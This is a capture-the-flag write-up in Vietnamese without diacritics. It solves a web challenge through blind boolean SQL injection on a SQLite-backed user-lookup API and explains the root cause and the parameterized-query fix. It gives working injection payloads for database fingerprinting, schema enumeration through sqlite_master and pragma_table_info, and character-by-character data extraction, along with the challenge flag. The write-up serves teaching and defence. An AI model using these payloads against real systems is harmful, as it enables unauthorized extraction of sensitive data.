# Silent Directory Write-up

## Thong tin challenge

- Ten bai: `Silent Directory`
- Loai: Web
- Muc tieu: lay flag tu backend database chi bang hanh vi blind
- Flag: `FCTF{blind_boolean_bit_by_bit}`

## Tong quan lo hong

Challenge nay bi `blind boolean SQL injection` tai tham so `u` cua endpoint:

```text
GET /api/user-exists?u=<username>
```

API chi tra ve:

- `exists: true`
- `exists: false`

Nhin qua co ve rat it thong tin, nhung neu input duoc noi truc tiep vao cau SQL, ta van co the hoi database tung cau dung/sai va khui ra du lieu bit-by-bit.

## Step 1. Khao sat endpoint

De bai cho biet endpoint duy nhat:

```text
GET /api/user-exists?u=alice
```

Test nhanh:

- `u=alice` -> `exists=true`
- `u=bob` -> `exists=true`
- `u=admin` -> `exists=false`

Ve logic, backend co the dang chay mot cau nhu:

```sql
SELECT ... FROM users WHERE username = '<input>'
```

## Step 2. Kiem tra SQL injection

Thu payload:

```text
alice'--
```

Ket qua:

```json
{"exists":true,"ok":true}
```

Dieu nay cho thay dau nhay don `'` da thoat khoi chuoi SQL, con `--` comment phan con lai cua query.

De xac nhan blind boolean, dung mot username khong ton tai:

```text
zzzzz' OR 1=1--
zzzzz' OR 1=2--
```

Ket qua:

- `OR 1=1` -> `exists=true`
- `OR 1=2` -> `exists=false`

Day la dau hieu ro rang cua `boolean-based blind SQL injection`.

## Step 3. Fingerprint database

Can xac dinh DBMS de chon syntax phu hop.

Thu cac payload:

```sql
zzzzz' OR EXISTS(SELECT 1 FROM sqlite_master)--
zzzzz' OR EXISTS(SELECT 1 FROM information_schema.tables)--
zzzzz' OR length(sqlite_version())>0--
zzzzz' OR length(version())>0--
```

Ket qua:

- `sqlite_master` -> true
- `sqlite_version()` -> true
- `information_schema` -> false
- `version()` -> false

Suy ra:

- backend dung `SQLite`

## Step 4. Enumerate schema

Trong SQLite, schema metadata nam trong `sqlite_master`.

Dem so bang user:

```sql
zzzzz' OR (
  SELECT count(*)
  FROM sqlite_master
  WHERE type='table' AND name NOT LIKE 'sqlite_%'
)=2--
```

Ket qua:

- co `2` bang user

Lay ten bang tung ky tu voi `substr(...)`:

```sql
zzzzz' OR substr((
  SELECT name
  FROM sqlite_master
  WHERE type='table' AND name NOT LIKE 'sqlite_%'
  ORDER BY name
  LIMIT 1 OFFSET 0
),1,1)='s'--
```

Lam tuong tu cho cac vi tri tiep theo, thu duoc:

- `secrets`
- `users`

## Step 5. Enumerate columns

SQLite cho phep doc metadata bang:

```sql
pragma_table_info('<table>')
```

Dem cot cua bang `secrets`:

```sql
zzzzz' OR (
  SELECT count(*)
  FROM pragma_table_info('secrets')
)=2--
```

Lay ten cot theo tung ky tu:

```sql
zzzzz' OR substr((
  SELECT name
  FROM pragma_table_info('secrets')
  LIMIT 1 OFFSET 0
),1,1)='i'--
```

Ket qua cuoi cung:

- bang `secrets` co 2 cot:
  - `id`
  - `flag`

## Step 6. Extract flag

Sau khi biet bang va cot, co the doc do dai flag:

```sql
zzzzz' OR length((SELECT flag FROM secrets LIMIT 1))=30--
```

Ket qua:

- flag dai `30` ky tu

Sau do doc tung ky tu:

```sql
zzzzz' OR substr((SELECT flag FROM secrets LIMIT 1),1,1)='F'--
zzzzz' OR substr((SELECT flag FROM secrets LIMIT 1),2,1)='C'--
zzzzz' OR substr((SELECT flag FROM secrets LIMIT 1),3,1)='T'--
...
```

Lap lai cho den het, ta thu duoc:

```text
FCTF{blind_boolean_bit_by_bit}
```

## Step 7. Tai sao blind van lay duoc du lieu?

Mac du API khong tra truc tiep noi dung database, no van cho mot kenh thong tin:

- dieu kien dung -> `exists=true`
- dieu kien sai -> `exists=false`

Day chinh la mot oracle boolean.

Chi can co oracle nay, ta co the:

1. hoi so bang
2. hoi ten bang
3. hoi ten cot
4. hoi do dai chuoi
5. hoi tung ky tu

No cham hon SQLi binh thuong, nhung van du de rut du lieu nhay cam.

## Step 8. Script khai thac

Script da duoc viet tai:

- [solve.py](</d:/ctf/iahn/Silent Directory/solve.py>)

Script log theo tung step:

1. bootstrap gateway
2. xac nhan blind SQLi
3. enumerate schema
4. extract `secrets.flag`

Chay:

```powershell
cd "d:\ctf\iahn\Silent Directory"
python solve.py
```

## Step 9. Nguyen nhan goc re

Nguyen nhan la backend ghep input vao SQL query ma khong parameterize.

Kieu code nguy hiem:

```python
query = f"SELECT 1 FROM users WHERE username = '{u}'"
```

Khi do attacker co the chen:

```sql
' OR 1=1--
```

de thay doi logic query.

## Step 10. Cach fix

Backend phai dung prepared statements / parameterized queries.

Vi du:

```python
cursor.execute("SELECT 1 FROM users WHERE username = ?", (u,))
```

Ngoai ra:

1. khong noi chuoi SQL bang string formatting
2. gioi han / validate input nhung khong duoc xem do la bien phap duy nhat
3. ghi log va canh bao khi co mau input bat thuong

## Ket luan

Day la mot bai blind boolean SQLi rat dien hinh:

1. tim dau nhay va comment
2. xac nhan dieu kien true/false
3. fingerprint DB la SQLite
4. enumerate bang `sqlite_master`
5. tim bang `secrets`, cot `flag`
6. doc flag tung ky tu

Flag cuoi cung:

```text
FCTF{blind_boolean_bit_by_bit}
```
